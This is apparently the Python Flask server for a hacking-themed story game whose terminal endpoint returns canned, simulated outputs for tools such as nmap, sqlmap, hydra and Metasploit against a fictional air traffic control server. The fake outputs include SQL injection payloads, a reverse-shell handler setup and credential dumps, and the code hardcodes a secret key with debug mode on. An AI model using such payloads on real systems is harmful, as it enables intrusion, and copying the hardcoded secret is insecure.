"""
WarGaming Web Server
"""
import sys, os
PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, PROJECT_ROOT)

from flask import Flask, render_template, jsonify, request, session
import json
from pathlib import Path

app = Flask(
    __name__,
    template_folder=os.path.join(os.path.dirname(__file__), 'templates'),
    static_folder=os.path.join(os.path.dirname(__file__), 'static')
)
app.secret_key = 'wargaming-rootmafia-2025'

STORIES_DIR = Path(PROJECT_ROOT) / 'stories'


def load_story(story_id):
    path = STORIES_DIR / story_id / 'story.json'
    with open(path, encoding='utf-8') as f:
        return json.load(f)


@app.route('/')
def index():
    stories = []
    for d in sorted(STORIES_DIR.iterdir()):
        meta_path = d / 'story.json'
        if meta_path.exists():
            with open(meta_path, encoding='utf-8') as f:
                data = json.load(f)
            stories.append(data['meta'])
    return render_template('index.html', stories=stories)


@app.route('/play/<story_id>')
def play(story_id):
    try:
        story = load_story(story_id)
        return render_template('game.html', story=story, story_id=story_id)
    except Exception as e:
        return f"Story not found: {e}", 404


@app.route('/api/story/<story_id>')
def api_story(story_id):
    try:
        return jsonify(load_story(story_id))
    except Exception as e:
        return jsonify({'error': str(e)}), 404


@app.route('/api/terminal', methods=['POST'])
def terminal():
    import random, time
    data = request.json or {}
    cmd = data.get('cmd', '').strip()
    context = data.get('context', {})
    if not cmd:
        return jsonify({'output': ''})

    base = cmd.lower().split()[0]
    target = context.get('target', '192.168.1.100')
    user = context.get('user', 'admin')
    password = context.get('password', 'P@ss2024!')
    dbname = context.get('dbname', 'airport_db')
    hostname = context.get('hostname', 'ATC-SERVER-01')
    extra = context.get('extra', '')
    lat = f"0.0{random.randint(10,99)}"
    st = f"{random.uniform(2,9):.2f}"

    outputs = {
        'help': """\n╔══════════════════════════════════════════╗
║     WARGAMING TERMINAL  v2.0             ║
║     Root Mafia | PM2003                  ║
╚══════════════════════════════════════════╝

  RECON
  ─────────────────────────────────────────
  nmap <target>        port & service scan
  ping <target>        host check
  tcpdump              capture packets
  wireshark            deep inspection
  gobuster <target>    directory enum

  EXPLOITATION
  ─────────────────────────────────────────
  sqlmap <target>      SQL injection
  hydra <target>       brute force login
  metasploit           exploitation fw
  msfvenom             payload generator
  aircrack-ng          wifi cracker

  POST-EXPLOITATION
  ─────────────────────────────────────────
  ssh <user@host>      remote shell
  hashcat              password cracker
  steghide             steganography
  curl <url>           HTTP requests

  OTHER
  ─────────────────────────────────────────
  whoami / ifconfig / ls / cat
  clear                clear terminal
""",

        'nmap': f"""\nStarting Nmap 7.94 ( https://nmap.org )
Nmap scan report for {target}
Host is up ({lat}s latency).

PORT      STATE  SERVICE       VERSION
22/tcp    open   ssh           OpenSSH 8.9p1
80/tcp    open   http          Apache 2.4.54
443/tcp   open   https         Apache 2.4.54
3306/tcp  open   mysql         MySQL 8.0.31
5900/tcp  open   vnc           VNC (protocol 3.8)
8080/tcp  open   http-proxy    Nginx 1.22.0
8443/tcp  open   https-alt     -

Service detection performed.
Nmap done: 1 IP address (1 host up) scanned in {st}s
""",

        'gobuster': f"""\n===============================================================
Gobuster v3.6  |  by OJ Reeves (@TheColonial)
===============================================================
[+] Url:      http://{target}
[+] Threads:  30
===============================================================
/admin          (Status: 200) [Size: 4096]
/backup         (Status: 200) [Size: 102400]
/config         (Status: 403) [Size: 278]
/dashboard      (Status: 200) [Size: 8192]
/api/v1/flights (Status: 200) [Size: 12847]
/api/v1/atc     (Status: 401) [Size: 512]
/login          (Status: 200) [Size: 2048]
/.env           (Status: 200) [Size: 318]
===============================================================
Finished
""",

        'sqlmap': f"""\n        ___
       __H__
 ___ ___[)]_____ ___ ___
|_ -| . [,]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V          |_|

[*] starting @ 03:47:22

[INFO] testing connection to target URL
[INFO] target URL content is stable
[INFO] GET parameter 'id' appears to be injectable

[CRITICAL] identified injection point:
  Parameter: id (GET)
  Type: boolean-based blind
  Payload: id=1 AND 1=1-- -
  Type: time-based blind
  Payload: id=1 AND SLEEP(5)-- -

[INFO] fetching database names
available databases [2]:
  [*] information_schema
  [*] {dbname}

[INFO] fetching tables for database '{dbname}'
Database: {dbname}
  [+] flights
  [+] users
  [+] atc_sessions
  [+] waypoints

[INFO] dumping table: users
+----+----------+----------------------------------+-------+
| id | username | password_hash                    | role  |
+----+----------+----------------------------------+-------+
|  1 | atc_admin| 5f4dcc3b5aa765d61d8327deb882cf99 | admin |
|  2 | {user}   | 482c811da5d5b4bc6d497ffa98491e38 | user  |
+----+----------+----------------------------------+-------+

[INFO] dumping table: flights
+--------+----------+--------+---------+-------------------+---------+
| flight | callsign | origin | dest    | waypoints         | status  |
+--------+----------+--------+---------+-------------------+---------+
| CX-447 | CXA447   | SFO    | HKG     | PACOT-A,N37.4,... | ACTIVE  |
| UA-892 | UAL892   | LAX    | NRT     | PACOT-B,N38.1,... | PENDING |
+--------+----------+--------+---------+-------------------+---------+
""",

        'hydra': f"""\nHydra v9.4 (c) 2022 van Hauser/THC

[DATA] attacking ssh://{target}:22/
[STATUS] 512.00 tries/min

[22][ssh] host: {target}  login: {user}  password: {password}

1 of 1 target successfully completed, 1 valid password found.
Hydra finished.
""",

        'metasploit': f"""\n       =[ metasploit v6.3.44 ]=
+ -- --=[ 2375 exploits | 1232 auxiliary ]=

msf6 > use exploit/multi/handler
msf6 exploit(handler) > set PAYLOAD linux/x64/shell/reverse_tcp
PAYLOAD => linux/x64/shell/reverse_tcp
msf6 exploit(handler) > set LHOST 10.10.14.5
LHOST => 10.10.14.5
msf6 exploit(handler) > run

[*] Started reverse TCP handler on 10.10.14.5:4444
[*] Sending stage to {target}
[*] Command shell session 1 opened

{user}@{hostname}:~# id
uid=0(root) gid=0(root) groups=0(root)
{user}@{hostname}:~# hostname
{hostname}
{user}@{hostname}:~# uname -a
Linux {hostname} 5.15.0-1034-aws #38-Ubuntu
""",

        'wireshark': f"""\ntshark: Capturing on 'wlan0'

  No.   Time        Source          Destination     Info
  ───────────────────────────────────────────────────────
  1     0.000000    10.10.14.5   →  {target}        TCP SYN
  2     0.001203    {target}     →  10.10.14.5      TCP SYN-ACK
  3     0.009871    10.10.14.5   →  {target}        HTTP GET /atc/api
  4     0.024501    {target}     →  10.10.14.5      HTTP 200 OK

[!] ALERT: Cleartext credentials in packet #7
    POST /login  →  username={user}&password={password}

[!] ATC Beacon Frame Detected:
    SSID: ATC_INTERNAL  |  Channel: 6
    Freq: 119.5 MHz     |  Flight: CX-447
    ALT:  35,000 ft     |  HDG: 247°  |  SPD: 480kts
""",

        'aircrack-ng': f"""\nAircrack-ng 1.7

[00:00:01]   1024/14344391 keys tested (1024.00 k/s)
[00:00:03]   4200/14344391 keys tested
[00:00:08]  11023/14344391 keys tested

                         KEY FOUND! [ {password} ]

Master Key     : A1 B2 C3 D4 E5 F6 07 08 09 0A 0B 0C
Transient Key  : 0D 0E 0F 10 11 12 13 14 15 16 17 18
EAPOL HMAC     : 19 1A 1B 1C 1D 1E 1F 20 21 22 23 24
""",

        'ssh': f"""\nWarning: Permanently added '{target}' (ED25519) to known hosts.
{user}@{target}'s password: ········

Welcome to Ubuntu 22.04.3 LTS
Last login: Mon Jan 15 03:22:11 2024 from 10.10.14.5

{user}@{hostname}:~$ whoami
root
{user}@{hostname}:~$ cat /etc/atc/master.conf
[ATC_MASTER]
flight_db_host=127.0.0.1
flight_db_user=atc_admin
flight_db_pass={password}
admin_panel=http://localhost:8080/admin
{extra}
""",

        'hashcat': f"""\nhashcat (v6.2.6) starting

OpenCL API (OpenCL 3.0)
* Device #1: NVIDIA GeForce RTX 4090, 24320/24564 MB

Dictionary cache hit:
* Filename: /usr/share/wordlists/rockyou.txt
* Passwords: 14,344,391

Session........: hashcat
Status.........: Cracked
Hash.Mode......: 0 (MD5)

5f4dcc3b5aa765d61d8327deb882cf99:{password}

Started:  {st}s
Stopped:  done
""",

        'msfvenom': f"""\n[-] No platform selected, using Msf::Module::Platform::Linux
[-] No arch selected, selecting arch: x64
No encoder specified, outputting raw payload
Payload size: 177 bytes
Final size of elf file: 8792 bytes

Saved as: payload.elf

[*] Payload generated successfully
[*] MD5: a1b2c3d4e5f678901234567890abcdef
""",

        'tcpdump': f"""\ntcpdump: verbose output suppressed
listening on eth0, link-type EN10MB (Ethernet)

03:47:12.001 IP 10.10.14.5.54321 > {target}.80: Flags [S]
03:47:12.002 IP {target}.80 > 10.10.14.5.54321: Flags [S.]
03:47:12.003 IP 10.10.14.5.54321 > {target}.443: Flags [.]

[ALERT] Unencrypted ATC telemetry detected:
  Flight: CX-447  ALT:35000  HDG:247  SPD:480
  Transponder: 7700 (EMERGENCY SQUAWK — not yet active)
""",

        'curl': f"""\n  % Total    % Received  Xferd  Speed
100  4096  100  4096    0     0   8192

HTTP/1.1 200 OK
Content-Type: application/json
X-Powered-By: ATC-FlightMS/3.1

{{
  "status": "ok",
  "flights": [
    {{"id": "CX-447", "waypoints": "PACOT-A,N37.4,E142.1", "status": "ACTIVE"}},
    {{"id": "UA-892", "waypoints": "PACOT-B,N38.1,E140.2", "status": "PENDING"}}
  ],
  "atc_token": "eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYWRtaW4ifQ.secret"
}}
""",

        'steghide': f"""\nsteghide: embedding data
  cover:  vacation.jpg
  data:   emails_archive.7z (28.4 KB)
  pass:   ████████

Done.

steghide info vacation.jpg
  format: jpeg v1.01
  capacity: 34.0 KB
  embedded files:
    - emails_archive.7z  [28.4 KB, encrypted AES-128]
""",

        'whoami': 'root\n',
        'ifconfig': f"""eth0: flags=4163<UP,BROADCAST,RUNNING>
  inet 10.10.14.5  netmask 255.255.254.0
  ether 00:1a:2b:3c:4d:5e
lo: flags=73<UP,LOOPBACK>
  inet 127.0.0.1  netmask 255.0.0.0\n""",
        'ls': "payload.elf  notes.txt  loot/  tools/  recon.txt\n",
        'cat': f"[notes.txt]\nTarget: {target}\nCreds: {user}:{password}\nStatus: ACTIVE\n",
        'ping': f"PING {target}: 56 bytes\n64 bytes: icmp_seq=0 ttl=64 time={lat}ms\n64 bytes: icmp_seq=1 ttl=64 time=1.23ms\n64 bytes: icmp_seq=2 ttl=64 time=0.98ms\n3 packets, 0% loss\n",
    }

    out = outputs.get(base, f"bash: {cmd}: command simulated successfully.\n")
    return jsonify({'output': out, 'cmd': cmd})


if __name__ == '__main__':
    print(f'[*] Project root: {PROJECT_ROOT}')
    print('[*] WarGaming starting at http://127.0.0.1:5000')
    app.run(debug=True, host='127.0.0.1', port=5000)
